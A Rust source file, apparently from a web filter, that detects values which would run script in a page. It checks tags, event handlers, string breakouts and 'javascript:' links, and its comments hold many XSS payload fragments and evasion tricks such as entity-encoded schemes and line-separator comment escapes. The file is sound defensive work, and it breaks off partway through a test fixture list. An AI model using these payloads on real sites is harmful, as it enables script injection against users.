//! Tells text that would run script in a page from text that would not.
//!
//! A value that ends up in a page runs script in a few ways: it brings a
//! tag that runs things (`<script>`, `<svg onload=...>`), it leaves the
//! attribute it was put in and adds an event handler, it is a link that
//! is script (`javascript:...`), or it leaves the string it was put in
//! inside a script. Those are looked for; `<`, quotes and the word
//! "javascript" on their own are not.

/// Tags that run or load something by being there.
const TAGS: [&str; 12] = [
    "script", "iframe", "frame", "object", "embed", "applet", "svg", "math", "base", "meta",
    "link", "style",
];

/// Those of them that do nothing without an attribute: `<object>` and
/// `<link>` are what text about a page or a repository names.
const INERT: [&str; 6] = ["object", "embed", "applet", "base", "meta", "link"];

/// Tags whose closing form ends the text a value was put in.
const CLOSING: [&str; 4] = ["script", "style", "title", "textarea"];

/// What event handler attributes start with, after `on`. None of them
/// makes a word of English with it: "online", "once" and "only" are none.
const EVENTS: &[&str] = &[
    "error",
    "load",
    "unload",
    "before",
    "after",
    "click",
    "dblclick",
    "auxclick",
    "contextmenu",
    "mouse",
    "key",
    "focus",
    "blur",
    "change",
    "submit",
    "reset",
    "input",
    "invalid",
    "select",
    "search",
    "toggle",
    "pointer",
    "gotpointer",
    "lostpointer",
    "touch",
    "gesture",
    "wheel",
    "scroll",
    "resize",
    "drag",
    "drop",
    "copy",
    "cut",
    "paste",
    "animation",
    "transition",
    "webkit",
    "moz",
    "begin",
    "end",
    "repeat",
    "start",
    "finish",
    "bounce",
    "page",
    "hashchange",
    "popstate",
    "message",
    "play",
    "pause",
    "canplay",
    "rate",
    "seek",
    "stalled",
    "suspend",
    "abort",
    "emptied",
    "progress",
    "timeupdate",
    "volume",
    "waiting",
    "duration",
    "cue",
    "content",
    "security",
    "command",
    "fullscreen",
    "formdata",
    "unhandled",
    "rejection",
    "close",
    "cancel",
    "show",
    "slot",
    "storage",
    "online",
    "offline",
    "language",
    "visibility",
    "readystate",
    "activate",
    "deactivate",
];

/// Whether what follows `on` in the name of an attribute makes it an
/// event handler, and whether it is one of `EVENTS`. One that is not, as
/// browsers add them, is any other name of three letters or more: it
/// counts only with something to run, since other markup has attributes
/// called so (`onsale="true"`, `<status onstandby=yes>`).
fn event(name: &[u8]) -> Option<bool> {
    let known = EVENTS
        .iter()
        .any(|event| name.starts_with(event.as_bytes()));
    (known || name.len() >= 3).then_some(known)
}

/// Calls that script reaches for first.
const CALLS: [&str; 10] = [
    "alert",
    "prompt",
    "confirm",
    "eval",
    "settimeout",
    "setinterval",
    "fetch",
    "import",
    "atob",
    "function",
];

/// The objects a page has by name, through which the rest is reached:
/// `top.alert(1)`, `window['alert'](1)`.
const THROUGH: [&str; 7] = [
    "window",
    "top",
    "parent",
    "frames",
    "globalthis",
    "self",
    "this",
];

/// What script takes from the window, the document and the address, or
/// does with them. `window.` at the end of a sentence, `document.pdf` and
/// `${location.city}` are none of it.
const OF_WINDOW: [&str; 15] = [
    "addeventlistener",
    "location",
    "document",
    "name",
    "open",
    "top",
    "parent",
    "frames",
    "localstorage",
    "sessionstorage",
    "history",
    "navigator",
    "origin",
    "postmessage",
    "close",
];
const OF_DOCUMENT: [&str; 22] = [
    "addeventlistener",
    "cookie",
    "domain",
    "write",
    "location",
    "url",
    "documenturi",
    "baseuri",
    "referrer",
    "body",
    "head",
    "documentelement",
    "forms",
    "scripts",
    "currentscript",
    "defaultview",
    "getelement",
    "queryselector",
    "createelement",
    "execcommand",
    "open",
    "designmode",
];
const OF_LOCATION: [&str; 13] = [
    "href",
    "hash",
    "search",
    "host",
    "pathname",
    "protocol",
    "port",
    "origin",
    "assign",
    "replace",
    "reload",
    "tostring",
    "ancestororigins",
];

fn space(byte: u8) -> bool {
    byte.is_ascii_whitespace() || byte == 0x0B || byte == 0
}

/// Whether an event handler attribute starts here, `on<event> =`, and
/// whether the event is one of `EVENTS`.
#[cfg(test)]
fn handler(at: &[u8]) -> Option<bool> {
    let name = at.strip_prefix(b"on")?;
    let letters = name.iter().take_while(|b| b.is_ascii_lowercase()).count();
    let rest = &name[letters..];
    let assigned = rest.iter().find(|b| !space(**b)) == Some(&b'=');
    assigned.then(|| event(&name[..letters])).flatten()
}

/// Whether `text` starts with `word`, allowing the tabs and line breaks
/// that browsers skip inside it. Returns what follows.
#[cfg(test)]
fn spelled<'a>(text: &'a [u8], word: &str) -> Option<&'a [u8]> {
    let mut text = text;
    for letter in word.bytes() {
        while let [b'\t' | b'\r' | b'\n' | 0, rest @ ..] = text {
            text = rest;
        }
        text = text.strip_prefix(&[letter])?;
    }
    Some(text)
}

/// Whether a tag that runs or loads something, or the closing tag of what
/// a value may have been put in, starts at the `<` at `at`.
fn tag(value: &[u8], at: usize) -> bool {
    let after = &value[at + 1..];
    let (closing, name) = match after.strip_prefix(b"/") {
        Some(name) => (true, name),
        None => (false, after),
    };
    let letters = name
        .iter()
        .take_while(|b| b.is_ascii_alphanumeric())
        .count();
    let ends = name
        .get(letters)
        .is_none_or(|b| space(*b) || matches!(b, b'/' | b'>'));
    // A script named through a namespace, which XHTML and SVG run all the
    // same: `<x:script xmlns:x="http://www.w3.org/1999/xhtml">`. Feeds
    // have an `<atom:link>` in them, and nothing else is looked for so.
    if !closing
        && name.get(letters) == Some(&b':')
        && name[letters + 1..]
            .strip_prefix(b"script")
            .is_some_and(|rest| {
                rest.first()
                    .is_none_or(|b| space(*b) || matches!(b, b'/' | b'>'))
            })
    {
        return true;
    }
    let tags: &[&str] = if closing { &CLOSING } else { &TAGS };
    let is = |tag: &&str| tag.as_bytes() == &name[..letters];
    let bare = !closing && name.get(letters) == Some(&b'>') && INERT.iter().any(is);
    ends && !bare && tags.iter().any(is)
}

/// What follows a quote, after what may stand between the end of a string
/// in a script and the next thing in it: the end of a statement or of a
/// call (`;`, `)`, `]`, `}`), an operator, blanks. And whether a line
/// ended on the way.
fn past(after: &[u8]) -> (&[u8], bool) {
    let mut rest = after;
    let mut line = false;
    // Not `>` or `:`: after a quote those are a tag's end and a key of
    // JSON, and what follows is text:
    // `<p class="note">fetch(url) returns a promise</p>`.
    while let [
        byte @ (b';' | b'+' | b'-' | b'*' | b'/' | b',' | b')' | b'}' | b']' | b'(' | b'[' | b'^'
        | b'|' | b'&' | b'%' | b'?' | b'<' | b'=' | b'!' | b'~' | b' ' | b'\t' | b'\n'
        | b'\r' | 0x0B | 0x0C),
        more @ ..,
    ] = rest
    {
        line |= matches!(byte, b'\n' | b'\r');
        rest = more;
    }
    (rest, line)
}

/// Whether what follows a quote leaves a string in a script and reaches
/// for something: `";alert(1)//`, `'-alert(1)-'`, `']);alert(1)//`,
/// `'^alert(1)^'`, and on a line of its own, `"\nalert(1)//`.
fn leaves_string(after: &[u8]) -> bool {
    let (rest, line) = past(after);
    // Across a line break, only a call: a quoted word at the end of a line
    // of prose may have `Document.pdf` on the next.
    rest.len() < after.len() && if line { acts(rest) } else { sink(rest) }
}

/// Whether script does something here, as prose does not: a call, a
/// method called (`document.write(x)`, `location.assign(x)`), or sending
/// the page elsewhere.
fn acts(at: &[u8]) -> bool {
    call(at) || method(at) || redirects(at)
}

/// Whether a method that writes the page or sends it elsewhere is called
/// here, with something to call it with: `document.write(x)`,
/// `window.location.assign(x)`. `document.querySelector` named in prose,
/// and a file called `Document.final(2).pdf`, are not.
fn method(at: &[u8]) -> bool {
    let objects = [
        &b"window."[..],
        b"document.",
        b"location.",
        b"top.",
        b"parent.",
    ];
    let (mut rest, mut object) = (at, false);
    while let Some(after) = objects.iter().find_map(|object| rest.strip_prefix(*object)) {
        (rest, object) = (after, true);
    }
    let methods = ["write", "writeln", "assign", "replace", "open"];
    object
        && methods.iter().any(|method| {
            rest.strip_prefix(method.as_bytes())
                .is_some_and(|rest| matches!(rest, [b'(', next, ..] if *next != b')'))
        })
}

/// Whether script sends the page elsewhere here: `location=`,
/// `document.location =`, `window.top.location.href =`. Bare, or after
/// `self.` as Python writes, `location` takes its `=` at once:
/// `location = "West Europe"` is a line of a config file.
fn redirects(at: &[u8]) -> bool {
    let objects = [&b"window."[..], b"document.", b"top.", b"parent."];
    let (mut rest, mut named) = (at.strip_prefix(b"self.").unwrap_or(at), false);
    while let Some(after) = objects.iter().find_map(|object| rest.strip_prefix(*object)) {
        (rest, named) = (after, true);
    }
    let Some(rest) = rest.strip_prefix(b"location") else {
        return false;
    };
    let (rest, named) = match rest.strip_prefix(b".href") {
        Some(rest) => (rest, true),
        None => (rest, named),
    };
    let start = match named {
        true => rest.iter().position(|b| !space(*b)).unwrap_or(rest.len()),
        false => 0,
    };
    rest[start..].starts_with(b"=") && !rest[start..].starts_with(b"==")
}

/// Whether script calls one of the things it reaches for here, with
/// something to call it with: `alert(1)`, ``alert`1` ``. Prose names a
/// function as `fetch()`.
fn call(at: &[u8]) -> bool {
    CALLS.iter().any(|sink| {
        at.strip_prefix(sink.as_bytes())
            .is_some_and(|rest| match rest {
                [b'(', b')', ..] => false,
                [b'(' | b'`', ..] => true,
                _ => false,
            })
    })
}

/// Whether what follows the `:` of a link that is script runs: anything
/// right after it, and after a space, only a call. `JavaScript: The Good
/// Parts` and `JavaScript: fetch() in depth` are titles; `javascript:
/// alert(1)` runs. Tabs and line breaks the browser takes out of a link,
/// but in text they end a heading: `JavaScript:\nReact, Vue`. After them,
/// only what script reaches for.
fn runs(after: &[u8], comments: &Comments) -> bool {
    let start = (after.iter())
        .position(|b| !matches!(b, b'\t' | b'\n' | b'\r'))
        .unwrap_or(after.len());
    let (broken, after) = (start > 0, &after[start..]);
    // A link that does nothing, as pages are full of them, and as the
    // pages' own scripts report them: `javascript:void(0)`, `javascript:;`.
    if !after.is_empty() && does_nothing(after, comments) {
        return false;
    }
    match after.first() {
        Some(byte) if space(*byte) => {
            let start = after.iter().position(|b| !space(*b)).unwrap_or(after.len());
            acts(&after[start..])
        }
        Some(_) if broken => acts(after),
        first => first.is_some(),
    }
}

/// Where the comments of a value's links end: a `//` after the `:` of a
/// link that is script is a comment to the end of the value, and the link
/// does nothing, unless something after it ends the line.
///
/// A line may end in more ways than two: U+2028, U+2029. Or be written so
/// that whoever decodes the value once more finds an end: `//%0aalert(1)`.
/// Or as a number that a page's HTML makes one of: `//&#8232;alert(1)`.
///
/// The last such place is looked for once for a value. Every comment in it
/// runs to its end, so each is clean exactly when it starts after that
/// place. Looked for behind each `//` anew, a value of nothing but
/// `javascript://` was read through once for each of them: a 60 KiB header
/// took a seventh of a second, and a megabyte of body half a minute, with
/// no finding (the review of 2026-12-15).
struct Comments<'a> {
    value: &'a [u8],
    /// Past the last place that ends a line.
    clean_from: std::cell::OnceCell<usize>,
}

impl<'a> Comments<'a> {
    fn of(value: &'a [u8]) -> Self {
        Self {
            value,
            clean_from: std::cell::OnceCell::new(),
        }
    }

    /// Whether nothing ends `comment`, which is the end of the value.
    fn to_the_end(&self, comment: &[u8]) -> bool {
        debug_assert!(std::ptr::eq(
            comment.as_ptr_range().end,
            self.value.as_ptr_range().end
        ));
        let clean_from = *self.clean_from.get_or_init(|| {
            let value = self.value;
            [
                memchr::memrchr3(b'\n', b'\r', b'%', value),
                memchr::memmem::rfind(value, b"\xe2\x80"),
                memchr::memmem::rfind(value, b"&#"),
            ]
            .into_iter()
            .flatten()
            .max()
            .map_or(0, |last| last + 1)
        });
        self.value.len().saturating_sub(comment.len()) >= clean_from
    }
}

/// Whether what follows the `:` of a link that is script does nothing:
/// `void(0)`, `void 0`, `void(null)`, `;`, a number (`javascript:2.8.18`
/// is what a library says its version is), or a comment to the end, and
/// after it the value ends or what the link was written in goes on: the
/// quote of a string of JSON or of an attribute, the next parameter of a
/// query. `void(0);alert(1)` and `void(0),alert(1)` do something, and so
/// does a comment that a line break ends, or may once it is decoded. A
/// `<` or `>` is not taken for the end of a tag: `void(0)<alert(1)`
/// compares, and calls to do so.
///
/// What goes on is told from script by what script cannot be. After
/// `void(0)` or a number, a quote or a `\` is an error, and nothing of the
/// link is run. Where a statement would begin, a quote begins a string,
/// and `'a'.replace('a',alert)` is one that calls: only a string that
/// never ends, or that a name follows as the next key of JSON does
/// (`","id":1`), is an error there, and one with an escape in it is
/// neither, since it may end elsewhere than it seems to; and a `\` is an
/// error but before a `u`, which writes a letter (`\u0061lert(1)`).
fn does_nothing(after: &[u8], comments: &Comments) -> bool {
    // What a browser takes out of a link before it reads the script, or
    // decodes in it: where one byte decides, such a byte before it leaves
    // the decision open, and what is open runs.
    let taken_out = |b: &u8| matches!(b, b'\t' | b'\n' | b'\r' | b'%');
    let simple = |b: &u8| b.is_ascii_alphanumeric() || matches!(b, b'\'' | b'"' | b' ');
    let mut rest = after;
    // Whether something stands before what goes on that no string and no
    // name may follow.
    let mut said = true;
    if let Some(void) = rest.strip_prefix(b"void") {
        let inside = match void {
            [b'(', inside @ ..] => inside,
            [b' ', inside @ ..] => inside,
            _ => return false,
        };
        let length = inside.iter().take_while(|b| simple(b)).count();
        rest = match (void[0], inside.get(length)) {
            (b'(', Some(b')')) if length <= 8 => &inside[length + 1..],
            (b' ', _) if length > 0 && !inside[..length].contains(&b' ') => &inside[length..],
            _ => return false,
        };
    } else if let Some(open) = rest.strip_prefix(b"(void)") {
        rest = open;
    } else if rest.first().is_some_and(u8::is_ascii_digit) {
        let length = (rest.iter())
            .take_while(|b| b.is_ascii_digit() || **b == b'.')
            .count();
        rest = &rest[length..];
    } else {
        said = false;
    }
    while let [byte @ (b';' | b' ' | b'\t'), more @ ..] = rest {
        // After a `;` the next statement begins.
        said &= *byte != b';';
        rest = more;
    }
    if let Some(comment) = rest.strip_prefix(b"//") {
        return comments.to_the_end(comment);
    }
    match rest {
        [] | [b'}' | b')' | b']', ..] => true,
        // No string follows `void(0)` or a number. A `\` may: a name can
        // go on with one (`void al\u0065rt(1)`, `1..\u0063onstructor`),
        // which the next arm reads.
        [b'"' | b'\'', ..] if said => true,
        [b'\\', next, ..] => *next != b'u' && !taken_out(next),
        [b'\\'] => true,
        [quote @ (b'"' | b'\''), string @ ..] => {
            let end = string.iter().position(|b| b == quote);
            let inside = &string[..end.unwrap_or(string.len())];
            let Some(end) = end else {
                // One that never ends is script only where its quote is
                // spelled: `'a%27.replace(/a/,alert)`, `'a&apos;.replace(`,
                // and `%<TAB>27`, which is `%27` once the browser has
                // taken the tab out. "terms &amp; conditions" and "save
                // 20%" are the text of the link, after the quote that
                // ended it.
                let spelled = |at: usize| match &inside[at..] {
                    [b'%', next, ..] => matches!(next, b'2' | b'\t' | b'\n' | b'\r'),
                    rest => [&b"&#"[..], b"&quot", b"&apos"]
                        .iter()
                        .any(|quote| rest.starts_with(quote)),
                };
                return !memchr::memchr2_iter(b'%', b'&', inside).any(spelled);
            };
            // A string with an escape in it is not what it looks like:
            // `'\'x'` goes on past its second quote, and `'\x3cscript\x3e'`
            // is a tag once the browser shows what the link gave, as
            // `%3c` and `&lt;` are before the link is run at all.
            if inside.iter().any(|b| matches!(b, b'\\' | b'%' | b'&')) {
                return false;
            }
            let mut next = &string[end + 1..];
            while let [b' ' | b'\t', more @ ..] = next {
                next = more;
            }
            // `'a' in alert(1)` calls, to see what it is in.
            let word = (next.iter())
                .take_while(|b| b.is_ascii_alphanumeric())
                .count();
            // `i<TAB>n` and `i%6e` are `in` to the browser.
            let cut = next.get(word).is_some_and(taken_out)
                && (b"instanceof".starts_with(&next[..word]) || &next[..word] == b"in");
            match next {
                // A string and nothing else gives a page of that text,
                // and no tag is written without a `<`.
                [] => !inside.contains(&b'<'),
                // What no script has after a string.
                [b'"' | b'\'' | b'_' | b'$' | b'@' | b'#', ..] => true,
                [b'\\', escaped, ..] => *escaped != b'u' && !taken_out(escaped),
                _ => word > 0 && !cut && !matches!(&next[..word], b"in" | b"instanceof"),
            }
        }
        // The next parameter of a query the link was written in:
        // `&ep.link_domain=x`. As script, `void(0)&a=1` is run by nothing.
        [b'&', name @ ..] => {
            let length = (name.iter())
                .take_while(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b'-'))
                .count();
            // `&top==alert(1)` compares, and calls to do so; and `=<TAB>=`
            // and `=%3d` are `==` to the browser.
            let assigned = name.get(length) == Some(&b'=')
                && !(name.get(length + 1)).is_some_and(|b| *b == b'=' || taken_out(b));
            (length > 0 && assigned)
                // A quote written as HTML writes it, which the page that
                // has the link reads as one: where what follows it can
                // begin no statement, as what follows a value of JSON
                // that was escaped so. `void(0)&quot;alert(1)` reads a
                // name and calls, where a page does not undo it.
                || said
                    && [&b"quot;"[..], b"#34;", b"#39;", b"apos;"]
                        .iter()
                        .find_map(|reference| name.strip_prefix(*reference))
                        .is_some_and(|next| {
                            matches!(next, [] | [b',' | b':' | b'}' | b']' | b')' | b'>' | b'&', ..])
                        })
        }
        _ => false,
    }
}

/// Whether `text` ends with `word`, allowing the tabs and line breaks that
/// browsers skip inside it. Returns what is before it.
fn spelled_before<'a>(text: &'a [u8], word: &str) -> Option<&'a [u8]> {
    let mut text = text;
    for letter in word.bytes().rev() {
        while let [rest @ .., b'\t' | b'\r' | b'\n' | 0] = text {
            text = rest;
        }
        text = text.strip_suffix(&[letter])?;
    }
    Some(text)
}

/// Whether the `:` at `at` ends the name of a link that is script. After
/// a letter the name is the end of another word.
fn scheme(comments: &Comments, at: usize) -> bool {
    let value = comments.value;
    let (before, after) = (&value[..at], &value[at + 1..]);
    let starts_word = |before: &[u8]| !before.last().is_some_and(u8::is_ascii_alphanumeric);
    let script = spelled_before(before, "javascript")
        .or_else(|| spelled_before(before, "vbscript"))
        .is_some_and(starts_word)
        && runs(after, comments);
    script
        || spelled_before(before, "data")
            .is_some_and(|before| starts_word(before) && after.starts_with(b"text/html"))
}

/// Where the name of an event handler starts that the `=` at `at` gives
/// a value to, if it is one and stands where an attribute can: after a
/// space, a `/` or the quote that ended the attribute before it. And
/// whether the event is one of `EVENTS`.
fn handler_before(value: &[u8], at: usize) -> Option<(usize, bool)> {
    let mut end = at;
    while end > 0 && space(value[end - 1]) {
        end -= 1;
    }
    let mut start = end;
    while start > 0 && value[start - 1].is_ascii_lowercase() {
        start -= 1;
    }
    // Internet Explorer took a backtick for a quote: ``<img src=`x`onerror=..>``.
    let stands = start > 0
        && (space(value[start - 1]) || matches!(value[start - 1], b'/' | b'"' | b'\'' | b'`'));
    let known = event(value[start..end].strip_prefix(b"on")?)?;
    stands.then_some((start, known))
}

/// Whether what an attribute is given reaches for something.
fn sets_off(given: &[u8]) -> bool {
    let start = given.iter().position(|b| !space(*b)).unwrap_or(given.len());
    let given = &given[start..];
    let given = match given {
        [b'"' | b'\'', given @ ..] => given,
        given => given,
    };
    reaches(given)
}

/// What a character reference stands for that starts here, and how long
/// it is: those that can spell the name of a link, which a browser undoes
/// in an attribute before it reads the link, and the two that spell what
/// a link that does nothing is told by (`&percnt;27` is `%27`, a quote;
/// `=&equals;` is `==`). In lower case, as the value is.
fn reference(at: &[u8]) -> Option<(u8, usize)> {
    let named = [
        (&b"&colon;"[..], b':'),
        (b"&sol;", b'/'),
        (b"&tab;", b'\t'),
        (b"&newline;", b'\n'),
        (b"&lpar;", b'('),
        (b"&rpar;", b')'),
        (b"&percnt;", b'%'),
        (b"&equals;", b'='),
    ];
    if let Some((name, byte)) = named.iter().find(|(name, _)| at.starts_with(name)) {
        return Some((*byte, name.len()));
    }
    let number = at.strip_prefix(b"&#")?;
    let (radix, digits) = match number.strip_prefix(b"x") {
        Some(hex) => (16, hex),
        None => (10, number),
    };
    let count = (digits.iter())
        .take_while(|b| (**b as char).is_digit(radix))
        .count();
    // Zeros before it are as many as one likes.
    let zeros = digits.iter().take_while(|b| **b == b'0').count();
    let text = std::str::from_utf8(&digits[zeros.min(count)..count]).ok()?;
    // Not zero, which a browser makes no byte of.
    let code = match text.len() {
        1..=3 => u32::from_str_radix(text, radix).ok()?,
        _ => return None,
    };
    let byte = u8::try_from(code).ok().filter(u8::is_ascii)?;
    let end = at.len() - digits.len() + count;
    let semicolon = usize::from(at.get(end) == Some(&b';'));
    Some((byte.to_ascii_lowercase(), end + semicolon))
}

/// The value with such references undone, if it has any.
fn undone(value: &[u8]) -> Option<Vec<u8>> {
    // Nearly no value has one, and nothing is copied for those.
    let first = memchr::memchr_iter(b'&', value).find(|at| reference(&value[*at..]).is_some())?;
    let mut out = value[..first].to_vec();
    let mut rest = &value[first..];
    while let Some(at) = memchr::memchr(b'&', rest) {
        out.extend_from_slice(&rest[..at]);
        rest = &rest[at..];
        let (byte, length) = reference(rest).unwrap_or((b'&', 1));
        out.push(byte);
        rest = &rest[length..];
    }
    out.extend_from_slice(rest);
    Some(out)
}

/// Whether a decoded value, in lower case, would run script in a page it
/// was put into: as it stands, or as a link whose name is spelled with
/// character references, `&#106;avascript:alert(1)`, which only a browser
/// undoes and only the name of a link is looked for behind.
pub fn script(value: &[u8]) -> bool {
    // Handlers need a `=` and references a `&`: nearly no value has
    // either, and one look says so for both.
    let marked = memchr::memchr2(b'=', b'&', value).is_some();
    direct(value, marked, true)
        || marked
            && undone(value).is_some_and(|plain| {
                let comments = Comments::of(&plain);
                memchr::memchr_iter(b':', &plain).any(|at| scheme(&comments, at))
            })
}

/// Whether a name of a path, decoded and in lower case, would run script
/// in a page it was put into. A path is not put where a link goes, so the
/// name of a link (`javascript:`) is nothing in it: a wiki has a page
/// called "JavaScript: The Good Parts".
pub fn script_in_path(value: &[u8]) -> bool {
    direct(value, memchr::memchr(b'=', value).is_some(), false)
}

/// Whether a decoded value, in lower case, would run script in a page it
/// was put into; with `links`, also as the name of a link.
///
/// Everything that is looked for has one of seven bytes in it, so the
/// value is not read through: those bytes are found, which a processor
/// does many at a time, and only what is around them is looked at.
fn direct(value: &[u8], handlers: bool, links: bool) -> bool {
    // Where the value first leaves what it was put in by a quote.
    let mut quoted = None;
    for at in memchr::memchr3_iter(b'<', b'"', b'\'', value) {
        let after = &value[at + 1..];
        if value[at] == b'<' {
            if tag(value, at) {
                return true;
            }
        } else {
            quoted.get_or_insert(at);
            if leaves_string(after) {
                return true;
            }
        }
    }
    for at in memchr::memchr2_iter(b'`', b'$', value) {
        let after = &value[at + 1..];
        if value[at] == b'`' {
            quoted = Some(quoted.map_or(at, |first: usize| first.min(at)));
            if leaves_string(after) {
                return true;
            }
        } else if after.first() == Some(&b'{') && sink(&after[1..]) {
            return true;
        }
    }
    if links {
        let comments = Comments::of(value);
        if memchr::memchr_iter(b':', value).any(|at| scheme(&comments, at)) {
            return true;
        }
    }
    // An event handler where a page would take it for one: after the quote
    // with which the value left the attribute it was put in; in a tag the
    // value opened and has not closed (after `List<String>` nothing is an
    // attribute); or, with something to run, after a space, which ends an
    // attribute that has no quotes: `x onmouseover=alert(1)`. "set
    // onerror=continue" runs nothing. An event that is not on the list
    // is one with something to run, wherever it stands: `<stock
    // onhand="5">` is what some other markup has.
    //
    // Where a tag is open is read once, from one handler to the next:
    // `read` is how far, `open` where the name of the open tag starts.
    let (mut read, mut open) = (0, None::<usize>);
    handlers
        && memchr::memchr_iter(b'=', value).any(|at| {
            let Some((start, known)) = handler_before(value, at) else {
                return false;
            };
            if known && quoted.is_some_and(|quote| start > quote) {
                return true;
            }
            let from = read.min(start);
            for found in memchr::memchr2_iter(b'<', b'>', &value[from..start]) {
                let found = from + found;
                if value[found] == b'>' {
                    open = None;
                    continue;
                }
                let name = &value[found + 1..];
                let name = name.strip_prefix(b"/").unwrap_or(name);
                if name.first().is_some_and(u8::is_ascii_alphabetic) {
                    open.get_or_insert(value.len() - name.len());
                }
            }
            read = start;
            known && open.is_some_and(|name| start > name)
                || (!known || space(value[start - 1])) && sets_off(&value[at + 1..])
        })
}

/// Whether script starts here with one of the things it reaches for.
fn sink(at: &[u8]) -> bool {
    // None of them starts with any other two letters, and few words do:
    // this is asked after every quote of a text.
    let [first, second, ..] = at else {
        return false;
    };
    if !matches!(
        &[*first, *second],
        b"ne"
            | b"wi"
            | b"to"
            | b"th"
            | b"pa"
            | b"fr"
            | b"gl"
            | b"se"
            | b"do"
            | b"lo"
            | b"al"
            | b"at"
            | b"pr"
            | b"co"
            | b"ev"
            | b"fe"
            | b"fu"
            | b"im"
    ) {
        return false;
    }
    reaches(at)
}

/// Whether script reaches for something here: one of the calls it makes
/// first, by its name or through the window (`top.alert(1)`,
/// `window['alert'](1)`), or what it takes from the document and the
/// address, or does with them.
fn reaches(at: &[u8]) -> bool {
    let at = at.strip_prefix(b"new ").unwrap_or(at);
    // Through the window, by any of its names (3) and those of the windows
    // around it (2). `self` and `this` (1) are what a line of Python or of
    // a class begins with too, and less counts after them.
    let (mut rest, mut through) = (at, 0);
    while let Some((object, after)) =
        (THROUGH.iter()).find_map(|object| Some((*object, rest.strip_prefix(object.as_bytes())?)))
    {
        let how = match object {
            "self" | "this" => 1,
            "window" | "globalthis" => 3,
            _ => 2,
        };
        match after {
            [b'.', after @ ..] => (rest, through) = (after, through.max(how)),
            // By its name in brackets: `window['alert'](1)`. `self[0]` is
            // Python.
            [b'[', b'\'' | b'"' | b'`', ..] => return true,
            [b'[', ..] => return how > 1,
            _ => break,
        }
    }
    let has = |members: &[&str], of: &[u8]| {
        members
            .iter()
            .any(|member| of.starts_with(member.as_bytes()))
    };
    // A handler set on the window or the document, by the event's name:
    // `window.onerror=alert`. `document.onboarding.pdf` is a file.
    let handles = |of: &[u8]| {
        of.strip_prefix(b"on").is_some_and(|name| {
            EVENTS
                .iter()
                .any(|event| name.starts_with(event.as_bytes()))
        })
    };
    if let Some(of) = rest.strip_prefix(b"document.") {
        return has(&OF_DOCUMENT, of) || handles(of);
    }
    if let Some(of) = rest.strip_prefix(b"location") {
        return match of.first() {
            Some(b'=') => true,
            Some(b'.') => has(&OF_LOCATION, &of[1..]),
            _ => through > 1,
        };
    }
    // `self.eval()` and `self.prompt(text)` are Python.
    let calls: &[&str] = if through == 1 {
        &["alert", "eval"]
    } else {
        &CALLS
    };
    let called = calls.iter().any(|call| {
        rest.strip_prefix(call.as_bytes()).is_some_and(|rest| {
            match rest {
                [b'(', b')', ..] => through != 1,
                [b'(' | b'`', ..] => true,
                // `alert?.(1)`, `alert.call(null,1)`, `(alert)(1)`.
                _ => [&b"?.("[..], b".call(", b".apply(", b".bind(", b")("]
                    .iter()
                    .any(|how| rest.starts_with(how)),
            }
        })
    });
    called || through == 3 && (has(&OF_WINDOW, rest) || handles(rest))
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The detector before it was made to pass over most bytes.
    fn script_before(value: &[u8]) -> bool {
        // Nearly every value has none of what any of this needs.
        if !value
            .iter()
            .any(|b| matches!(b, b'<' | b'"' | b'\'' | b'`' | b':' | b'$' | b'='))
        {
            return false;
        }
        // After a quote, and in a tag that is open: where its name starts.
        let (mut quoted, mut open) = (false, None);
        for (i, byte) in value.iter().enumerate() {
            let after = &value[i + 1..];
            let before = i.checked_sub(1).map(|i| value[i]);
            match byte {
                b'<' => {
                    if tag(value, i) {
                        return true;
                    }
                    // Any tag, once it is one, lets handlers follow until
                    // it is closed.
                    let name = after.strip_prefix(b"/").unwrap_or(after);
                    if name.first().is_some_and(u8::is_ascii_alphabetic) {
                        open.get_or_insert(value.len() - name.len());
                    }
                }
                b'>' => open = None,
                b'"' | b'\'' | b'`' => {
                    quoted = true;
                    // Out of a string in a script: `";alert(1)//`, `'-alert(1)-'`.
                    let (rest, line) = past(after);
                    let reaches = if line { acts(rest) } else { sink_before(rest) };
                    if rest.len() < after.len() && reaches {
                        return true;
                    }
                }
                b'$' if after.first() == Some(&b'{') && sink_before(&after[1..]) => return true,
                b'o' if before
                    .is_some_and(|b| space(b) || matches!(b, b'/' | b'"' | b'\'' | b'`'))
                    && handler(&value[i..]).is_some_and(|known| {
                        known && (quoted || open.is_some_and(|name| i > name))
                            || (!known || before.is_some_and(space))
                                && handler_sets_off(&value[i..])
                    }) =>
                {
                    return true;
                }
                // A link that is script. After a letter it is the end of
                // another word, and followed by a space it is a title
                // unless script follows.
                b'j' | b'v' | b'd' if !before.is_some_and(|b| b.is_ascii_alphanumeric()) => {
                    let at = &value[i..];
                    let scheme = spelled(at, "javascript")
                        .or_else(|| spelled(at, "vbscript"))
                        .and_then(|rest| spelled(rest, ":"));
                    let data = spelled(at, "data")
                        .and_then(|rest| spelled(rest, ":"))
                        .is_some_and(|rest| rest.starts_with(b"text/html"));
                    if scheme.is_some_and(|rest| runs(rest, &Comments::of(value))) || data {
                        return true;
                    }
                }
                _ => {}
            }
        }
        false
    }

    fn sink_before(at: &[u8]) -> bool {
        reaches(at)
    }

    /// Whether the handler that starts here is given something to run.
    fn handler_sets_off(at: &[u8]) -> bool {
        let given = at.iter().position(|b| *b == b'=').unwrap_or(at.len());
        sets_off(&at[(given + 1).min(at.len())..])
    }

    /// Texts put together at random from pieces of attacks and of
    /// ordinary writing: many near misses of everything that is looked for.
    pub fn mixtures(count: usize) -> Vec<Vec<u8>> {
        let pieces: [&[u8]; 107] = [
            b"<",
            b">",
            b"/",
            b"\"",
            b"'",
            b"`",
            b"$",
            b"{",
            b"}",
            b"(",
            b")",
            b"=",
            b":",
            b";",
            b" ",
            b"  ",
            b"\t",
            b"\n",
            b"\0",
            b"-",
            b"+",
            b",",
            b"script",
            b"svg",
            b"style",
            b"title",
            b"img",
            b"a",
            b"b",
            b"on",
            b"onload",
            b"onerror",
            b"onmouseover",
            b"onclick",
            b"one",
            b"only",
            b"javascript",
            b"java",
            b"vbscript",
            b"data:text/html",
            b"data",
            b"alert",
            b"alert(1)",
            b"document.",
            b"location=",
            b"window.",
            b"eval",
            b"fetch(",
            b"import",
            b"do",
            b"don't",
            b"job",
            b"very",
            b"it's",
            b"he said",
            b"1",
            b"x",
            b"\xc3\xa9",
            b"href",
            b"src",
            b"text/html",
            b":text/html",
            b"java\tscript",
            b"script:",
            b"vb",
            b" =",
            b"=\"",
            b"onload =",
            b"onx",
            b"non",
            b"0",
            b"x:",
